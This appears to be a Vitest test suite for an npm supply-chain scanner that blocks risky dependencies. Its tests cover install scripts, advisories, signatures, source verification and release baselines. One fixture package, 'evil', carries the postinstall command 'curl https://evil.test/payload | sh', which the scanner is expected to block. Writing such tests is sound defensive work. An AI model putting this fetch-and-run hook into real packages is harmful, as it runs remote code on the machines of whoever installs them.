import { mkdir, mkdtemp, readFile, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { tmpdir } from 'node:os';
import * as tar from 'tar';
import { describe, expect, test } from 'vitest';
import { scanProject } from '../../src/core/engine.js';
import type { RegistryClient, SourceVerifier } from '../../src/core/types.js';
import { createReleaseBaselineFromReport } from '../../src/policy/release-baseline.js';

const registry: RegistryClient = {
  async getPackageMetadata(name: string) {
    return {
      name,
      versions: {
        '1.0.0': {
          name,
          version: '1.0.0',
          scripts:
            name === 'package-with-postinstall' ? { postinstall: 'node fixture.js' } : undefined,
          dist: {
            tarball: `https://registry.example/${name}/-/${name}-1.0.0.tgz`
          }
        }
      },
      time: {
        '1.0.0': '2026-05-13T00:00:00.000Z'
      },
      'dist-tags': { latest: '1.0.0' }
    };
  },
  async resolveVersion(_name: string, range: string | undefined) {
    return range ?? '1.0.0';
  }
};

async function writePackageTarball(
  root: string,
  dirName: string,
  manifest: Record<string, unknown>,
  tarballName: string
): Promise<Buffer> {
  const sourceDir = join(root, dirName);
  await mkdir(sourceDir, { recursive: true });
  await writeFile(join(sourceDir, 'package.json'), JSON.stringify(manifest), 'utf8');
  const tarballPath = join(root, tarballName);
  await tar.c(
    {
      cwd: sourceDir,
      gzip: true,
      file: tarballPath,
      portable: true,
      prefix: 'package/'
    },
    ['.']
  );
  return readFile(tarballPath);
}

describe('scanProject', () => {
  test('scans package manifests and lockfiles using mocked registry metadata', async () => {
    const report = await scanProject({
      cwd: 'tests/fixtures/projects/basic-project',
      registry,
      env: { NPM_GATE_MODE: 'ci' },
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.findings.map((finding) => finding.package)).toEqual(
      expect.arrayContaining(['clean-package', 'package-with-postinstall'])
    );
    expect(
      report.findings.find((finding) => finding.package === 'package-with-postinstall')?.decision
    ).toBe('block');
  });

  test('does not fan out registry metadata for lockfile-only transitive packages', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-large-lockfile-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ private: true, dependencies: { direct: '1.0.0' } })
    );
    await writeFile(
      join(cwd, 'pnpm-lock.yaml'),
      [
        "lockfileVersion: '9.0'",
        'packages:',
        '  direct@1.0.0:',
        '    resolution: {integrity: sha512-fixture}',
        ...Array.from({ length: 350 }, (_, index) =>
          [
            `  transitive-${index}@1.0.0:`,
            '    resolution: {integrity: sha512-fixture}'
          ].join('\n')
        )
      ].join('\n')
    );
    const metadataCalls: string[] = [];
    const boundedRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        metadataCalls.push(name);
        if (name.startsWith('transitive-')) {
          throw new Error(`unexpected metadata lookup for ${name}`);
        }
        return {
          name,
          versions: {
            '1.0.0': {
              name,
              version: '1.0.0',
              repository: { type: 'git', url: 'https://example.test/direct.git' }
            }
          },
          time: { '1.0.0': '2026-01-01T00:00:00.000Z' },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion(_name: string, range: string | undefined) {
        return range ?? '1.0.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: boundedRegistry,
      env: { NPM_GATE_MODE: 'warn' },
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.findings.map((finding) => finding.package)).toEqual(['direct']);
    expect(metadataCalls).toEqual(['direct']);
  });

  test('applies injected vulnerability advisories to scan decisions', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-advisory-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({
        private: true,
        dependencies: { reviewed: '1.0.0' }
      })
    );

    const advisoryRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '0.9.0': { name, version: '0.9.0', repository: { type: 'git', url: 'test' } },
            '1.0.0': { name, version: '1.0.0', repository: { type: 'git', url: 'test' } }
          },
          time: {
            '0.9.0': '2026-01-01T00:00:00.000Z',
            '1.0.0': '2026-01-02T00:00:00.000Z'
          },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion(_name: string, range: string | undefined) {
        return range ?? '1.0.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: advisoryRegistry,
      env: { NPM_GATE_MODE: 'warn' },
      now: new Date('2026-05-14T00:00:00.000Z'),
      advisories: [
        {
          name: 'reviewed',
          versions: ['1.0.0'],
          type: 'vulnerability',
          severity: 'high',
          summary: 'Injected audit advisory'
        }
      ]
    });

    expect(report.findings).toHaveLength(1);
    expect(report.findings[0]).toMatchObject({
      package: 'reviewed',
      decision: 'warn',
      reasons: ['vulnerability advisory matched: Injected audit advisory']
    });
  });

  test('flags missing trusted publishing evidence for configured high-impact packages', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-trusted-publishing-scan-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ dependencies: { '@company/core': '1.0.0' } })
    );
    await writeFile(
      join(cwd, 'npm-gate.config.json'),
      JSON.stringify({
        highImpactPackageNames: ['@company/core'],
        requireTrustedPublishingForHighImpactPackages: true
      })
    );
    const trustedRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '1.0.0': {
              name,
              version: '1.0.0',
              dist: { provenance: true }
            }
          },
          time: { '1.0.0': '2026-01-01T00:00:00.000Z' },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion(_name: string, range: string | undefined) {
        return range ?? '1.0.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: trustedRegistry,
      env: { NPM_GATE_MODE: 'ci' },
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          package: '@company/core',
          reasons: expect.arrayContaining([
            'Trusted publishing evidence is missing for @company/core'
          ])
        })
      ])
    );
  });

  test('uses injected cryptographic signature verifier when required', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-signature-verification-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ dependencies: { 'left-pad': '1.3.0' } })
    );
    await writeFile(
      join(cwd, 'npm-gate.config.json'),
      JSON.stringify({
        requireCryptographicSignatureVerification: true
      })
    );
    const signatureRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '1.3.0': {
              name,
              version: '1.3.0',
              dist: { signatures: [{ keyid: 'fixture' }] }
            }
          },
          time: { '1.3.0': '2026-01-01T00:00:00.000Z' },
          'dist-tags': { latest: '1.3.0' }
        };
      },
      async resolveVersion(_name: string, range: string | undefined) {
        return range ?? '1.3.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: signatureRegistry,
      env: { NPM_GATE_MODE: 'ci' },
      signatureVerifier: {
        async verify() {
          return { status: 'unavailable', message: 'offline fixture' };
        }
      },
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          package: 'left-pad',
          reasons: expect.arrayContaining([
            'Cryptographic signature verification unavailable for left-pad@1.3.0'
          ])
        })
      ])
    );
  });

  test('emergency policy mode blocks denylisted direct dependencies', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-emergency-denylist-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ private: true, dependencies: { 'known-bad': '1.0.0' } })
    );
    await writeFile(
      join(cwd, 'npm-gate.config.json'),
      JSON.stringify({
        policyMode: 'emergency',
        emergencyDenylist: [
          { package: 'known-bad', versions: ['1.0.0'], reason: 'active incident' }
        ]
      })
    );

    const emergencyRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '1.0.0': {
              name,
              version: '1.0.0',
              repository: { type: 'git', url: 'https://example.test/known-bad.git' }
            }
          },
          time: { '1.0.0': '2026-01-02T00:00:00.000Z' },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion() {
        return '1.0.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: emergencyRegistry,
      env: { NPM_GATE_MODE: 'warn', NPM_GATE_POLICY_MODE: 'emergency' },
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.policyMode).toBe('emergency');
    expect(report.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          package: 'known-bad',
          decision: 'block',
          riskCategory: 'emergency_denylist_risk'
        })
      ])
    );
  });

  test('blocks injected malicious advisories', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-malicious-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({
        private: true,
        dependencies: { malicious: '1.0.0' }
      })
    );

    const advisoryRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '0.9.0': { name, version: '0.9.0', repository: { type: 'git', url: 'test' } },
            '1.0.0': { name, version: '1.0.0', repository: { type: 'git', url: 'test' } }
          },
          time: {
            '0.9.0': '2026-01-01T00:00:00.000Z',
            '1.0.0': '2026-01-02T00:00:00.000Z'
          },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion(_name: string, range: string | undefined) {
        return range ?? '1.0.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: advisoryRegistry,
      env: { NPM_GATE_MODE: 'warn' },
      now: new Date('2026-05-14T00:00:00.000Z'),
      advisories: [
        {
          name: 'malicious',
          versions: ['1.0.0'],
          type: 'malicious',
          severity: 'critical',
          summary: 'Injected malicious advisory'
        }
      ]
    });

    expect(report.findings[0]).toMatchObject({
      package: 'malicious',
      decision: 'block',
      canOverride: false,
      reasons: ['malicious advisory matched: Injected malicious advisory']
    });
  });

  test('runs configured source verification only for matching package rules', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-source-verification-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({
        private: true,
        dependencies: { verified: '1.0.0', skipped: '1.0.0' }
      })
    );
    await writeFile(
      join(cwd, 'npm-gate.config.json'),
      JSON.stringify({
        policyMode: 'strict',
        sourceVerification: {
          enabled: true,
          rules: [
            {
              package: 'verified',
              repository: 'owner/verified',
              tagTemplate: 'v{version}',
              commit: 'expected',
              required: true
            }
          ]
        }
      })
    );
    const calls: Array<{ repository: string; tag?: string; commit?: string }> = [];
    const sourceVerifier: SourceVerifier = {
      async resolveTagCommit(repository, tag) {
        calls.push({ repository, tag });
        return 'actual';
      },
      async hasCommit(repository, commit) {
        calls.push({ repository, commit });
        return commit === 'expected';
      }
    };
    const sourceRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '1.0.0': {
              name,
              version: '1.0.0',
              repository: { type: 'git', url: `https://github.com/owner/${name}.git` }
            }
          },
          time: { '1.0.0': '2026-01-02T00:00:00.000Z' },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion() {
        return '1.0.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: sourceRegistry,
      sourceVerifier,
      env: { NPM_GATE_MODE: 'warn' },
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(calls).toEqual([
      { repository: 'owner/verified', tag: 'v1.0.0' },
      { repository: 'owner/verified', commit: 'expected' }
    ]);
    expect(report.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          package: 'verified',
          decision: 'block',
          matchedSignals: expect.arrayContaining(['source-tag-commit-mismatch'])
        })
      ])
    );
    expect(report.findings.find((finding) => finding.package === 'skipped')?.matchedSignals).not.toContain(
      'source-tag-commit-mismatch'
    );
  });

  test('required source verification compares inspected tarball manifest before registry metadata', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-source-tarball-manifest-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ dependencies: { verified: '1.0.0' } })
    );
    await writeFile(
      join(cwd, 'npm-gate.config.json'),
      JSON.stringify({
        policyMode: 'strict',
        sourceVerification: {
          enabled: true,
          rules: [
            {
              package: 'verified',
              repository: 'owner/verified',
              tagTemplate: 'v{version}',
              commit: 'expected',
              required: true
            }
          ]
        }
      })
    );
    const sourceVerifier: SourceVerifier = {
      async resolveTagCommit() {
        return 'expected';
      },
      async hasCommit() {
        return true;
      },
      async fetchFile() {
        return JSON.stringify({
          name: 'verified',
          version: '1.0.0',
          repository: { type: 'git', url: 'https://github.com/owner/verified.git' }
        });
      }
    };
    const tarball = await writePackageTarball(
      cwd,
      'verified-tarball-src',
      {
        name: 'verified',
        version: '1.0.0',
        repository: { type: 'git', url: 'https://github.com/owner/verified.git' },
        scripts: { postinstall: 'node install.js' }
      },
      'verified-1.0.0.tgz'
    );
    const sourceRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '1.0.0': {
              name,
              version: '1.0.0',
              repository: { type: 'git', url: 'https://github.com/owner/verified.git' },
              dist: { tarball: 'https://registry.example/verified/-/verified-1.0.0.tgz' }
            }
          },
          time: { '1.0.0': '2026-01-02T00:00:00.000Z' },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion() {
        return '1.0.0';
      },
      async fetchTarball() {
        return tarball;
      },
      isSupportedTarballUrl() {
        return true;
      }
    };

    const report = await scanProject({
      cwd,
      registry: sourceRegistry,
      sourceVerifier,
      env: { NPM_GATE_MODE: 'ci' },
      analyzeTarballs: true,
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          package: 'verified',
          decision: 'block',
          matchedSignals: expect.arrayContaining(['source-manifest-mismatch'])
        })
      ])
    );
  });

  test('scan budget timeout returns a structured release-audit block finding', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-release-audit-timeout-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ dependencies: { slow: '1.0.0' } })
    );

    const slowRegistry = {
      async getPackageMetadata() {
        await new Promise((resolve) => setTimeout(resolve, 25));
        return {
          name: 'slow',
          versions: {
            '1.0.0': { name: 'slow', version: '1.0.0' }
          },
          'dist-tags': { latest: '1.0.0' },
          time: { '1.0.0': '2026-01-01T00:00:00.000Z' }
        };
      },
      async resolveVersion() {
        return '1.0.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: slowRegistry,
      env: { NPM_GATE_MODE: 'ci' },
      strict: true,
      policyMode: 'strict',
      production: true,
      auditTimeoutMs: 10,
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.findings).toEqual([
      expect.objectContaining({
        id: 'release-audit-timeout',
        package: 'gate:release-audit',
        decision: 'block',
        canOverride: false,
        matchedSignals: ['release-audit-timeout'],
        evidence: [
          expect.objectContaining({
            type: 'release-audit-timeout',
            value: expect.objectContaining({
              timeoutMs: 10,
              stage: expect.any(String),
              packageName: 'slow'
            })
          })
        ]
      })
    ]);
  });

  test('release audit auto-loads exact artifact baseline and reblocks changed tarballs', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-release-baseline-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ private: true, dependencies: { reviewed: '1.0.0' } })
    );
    const reviewedTarball = 'https://registry.example/reviewed/-/reviewed-1.0.0.tgz';
    const reviewedBuffer = await writePackageTarball(
      cwd,
      'reviewed-src',
      {
        name: 'reviewed',
        version: '1.0.0',
        main: 'index.js'
      },
      'reviewed.tgz'
    );
    const changedBuffer = await writePackageTarball(
      cwd,
      'reviewed-changed-src',
      {
        name: 'reviewed',
        version: '1.0.0',
        main: 'index.js',
        scripts: { postinstall: 'node install.js' }
      },
      'reviewed-changed.tgz'
    );
    let currentBuffer = reviewedBuffer;
    const baselineRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '1.0.0': {
              name,
              version: '1.0.0',
              dist: { tarball: reviewedTarball }
            }
          },
          time: { '1.0.0': '2026-01-01T00:00:00.000Z' },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion(_name: string, range: string | undefined) {
        return range ?? '1.0.0';
      },
      async fetchTarball() {
        return currentBuffer;
      }
    };
    const scanOptions = {
      cwd,
      registry: baselineRegistry,
      env: { NPM_GATE_MODE: 'ci' },
      strict: true,
      policyMode: 'strict' as const,
      production: true,
      analyzeTarballs: true,
      deepTarballInspection: true,
      now: new Date('2026-05-19T00:00:00.000Z')
    };
    const initialReport = await scanProject(scanOptions);
    const baseline = createReleaseBaselineFromReport(initialReport, {
      reason: 'BETA-2026 reviewed current dependency artifact',
      reviewedBy: 'security',
      now: new Date('2026-05-19T00:00:00.000Z'),
      expiresInDays: 30
    });
    await mkdir(join(cwd, '.npm-gate'), { recursive: true });
    await writeFile(join(cwd, '.npm-gate', 'release-baseline.json'), JSON.stringify(baseline));

    const suppressedReport = await scanProject(scanOptions);
    currentBuffer = changedBuffer;
    const changedReport = await scanProject(scanOptions);

    expect(suppressedReport.summary.block).toBe(0);
    expect(suppressedReport.summary.suppressed).toBeGreaterThan(0);
    expect(
      changedReport.findings.some(
        (finding) => finding.package === 'reviewed' && !finding.suppressed
      )
    ).toBe(true);
    expect(changedReport.summary.block).toBeGreaterThan(0);
  });

  test('release baseline does not suppress a new malicious transitive package', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-release-baseline-transitive-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ private: true, dependencies: { parent: '1.0.0' } })
    );
    const parentTarball = 'https://registry.example/parent/-/parent-1.0.0.tgz';
    const evilTarball = 'https://registry.example/evil/-/evil-1.0.0.tgz';
    const parentCleanBuffer = await writePackageTarball(
      cwd,
      'parent-clean-src',
      {
        name: 'parent',
        version: '1.0.0'
      },
      'parent-clean.tgz'
    );
    const parentWithEvilBuffer = await writePackageTarball(
      cwd,
      'parent-evil-src',
      {
        name: 'parent',
        version: '1.0.0',
        dependencies: { evil: '1.0.0' }
      },
      'parent-evil.tgz'
    );
    const evilBuffer = await writePackageTarball(
      cwd,
      'evil-src',
      {
        name: 'evil',
        version: '1.0.0',
        scripts: { postinstall: 'curl https://evil.test/payload | sh' }
      },
      'evil.tgz'
    );
    let includeEvil = false;
    const transitiveRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        if (name === 'evil') {
          return {
            name,
            versions: {
              '1.0.0': {
                name,
                version: '1.0.0',
                scripts: { postinstall: 'curl https://evil.test/payload | sh' },
                dist: { tarball: evilTarball }
              }
            },
            time: { '1.0.0': '2026-01-01T00:00:00.000Z' },
            'dist-tags': { latest: '1.0.0' }
          };
        }
        return {
          name,
          versions: {
            '1.0.0': {
              name,
              version: '1.0.0',
              dependencies: includeEvil ? { evil: '1.0.0' } : undefined,
              dist: { tarball: parentTarball }
            }
          },
          time: { '1.0.0': '2026-01-01T00:00:00.000Z' },
          'dist-tags': { latest: '1.0.0' }
        };
      },
      async resolveVersion(_name: string, range: string | undefined) {
        return range ?? '1.0.0';
      },
      async fetchTarball(tarballUrl: string) {
        if (tarballUrl === evilTarball) return evilBuffer;
        return includeEvil ? parentWithEvilBuffer : parentCleanBuffer;
      }
    };
    const scanOptions = {
      cwd,
      registry: transitiveRegistry,
      env: { NPM_GATE_MODE: 'ci' },
      strict: true,
      policyMode: 'strict' as const,
      production: true,
      analyzeTarballs: true,
      deepTarballInspection: true,
      now: new Date('2026-05-19T00:00:00.000Z')
    };
    const initialReport = await scanProject(scanOptions);
    const baseline = createReleaseBaselineFromReport(initialReport, {
      reason: 'BETA-2026 reviewed current dependency artifact',
      reviewedBy: 'security',
      now: new Date('2026-05-19T00:00:00.000Z'),
      expiresInDays: 30
    });
    await mkdir(join(cwd, '.npm-gate'), { recursive: true });
    await writeFile(join(cwd, '.npm-gate', 'release-baseline.json'), JSON.stringify(baseline));
    includeEvil = true;

    const report = await scanProject(scanOptions);

    expect(
      report.findings.some(
        (finding) =>
          finding.package === 'evil' &&
          finding.decision === 'block' &&
          !finding.suppressed &&
          finding.matchedSignals?.includes('lifecycle-script')
      )
    ).toBe(true);
  });

  test('propagates package-lock dependency paths into transitive lifecycle findings', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-lockfile-path-'));
    await writeFile(
      join(cwd, 'package-lock.json'),
      JSON.stringify({
        name: 'root-app',
        version: '0.0.0',
        lockfileVersion: 3,
        packages: {
          '': { name: 'root-app', version: '0.0.0' },
          'node_modules/parent': { version: '2.0.0' },
          'node_modules/parent/node_modules/child': { version: '3.0.0' }
        }
      })
    );

    const pathRegistry: RegistryClient = {
      async getPackageMetadata(name: string) {
        return {
          name,
          versions: {
            '3.0.0': {
              name,
              version: '3.0.0',
              scripts: name === 'child' ? { postinstall: 'node install.js' } : undefined,
              repository: { type: 'git', url: `https://example.test/${name}.git` }
            },
            '2.0.0': {
              name,
              version: '2.0.0',
              repository: { type: 'git', url: `https://example.test/${name}.git` }
            }
          },
          time: {
            '2.0.0': '2026-01-02T00:00:00.000Z',
            '3.0.0': '2026-01-02T00:00:00.000Z'
          },
          'dist-tags': { latest: name === 'child' ? '3.0.0' : '2.0.0' }
        };
      },
      async resolveVersion(_name, range) {
        return range ?? '1.0.0';
      }
    };

    const report = await scanProject({
      cwd,
      registry: pathRegistry,
      env: { NPM_GATE_MODE: 'warn' },
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          package: 'child',
          decision: 'block',
          dependencyPath: ['root-app@0.0.0', 'parent@2.0.0', 'child@3.0.0']
        })
      ])
    );
  });

  test('reports project source CDN findings as project-level runtime risk', async () => {
    const cwd = await mkdtemp(join(tmpdir(), 'npm-gate-project-runtime-'));
    await writeFile(
      join(cwd, 'package.json'),
      JSON.stringify({ private: true, dependencies: {} })
    );
    await writeFile(
      join(cwd, 'index.html'),
      '<script src="https://cdn.example/lottie-player@latest/index.js"></script>'
    );

    const report = await scanProject({
      cwd,
      registry,
      env: { NPM_GATE_MODE: 'warn' },
      policyMode: 'strict',
      now: new Date('2026-05-14T00:00:00.000Z')
    });

    expect(report.findings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          package: 'project:runtime-sources',
          decision: 'block',
          riskCategory: 'frontend_runtime_risk',
          matchedSignals: expect.arrayContaining(['project-cdn-latest'])
        })
      ])
    );
  });
});
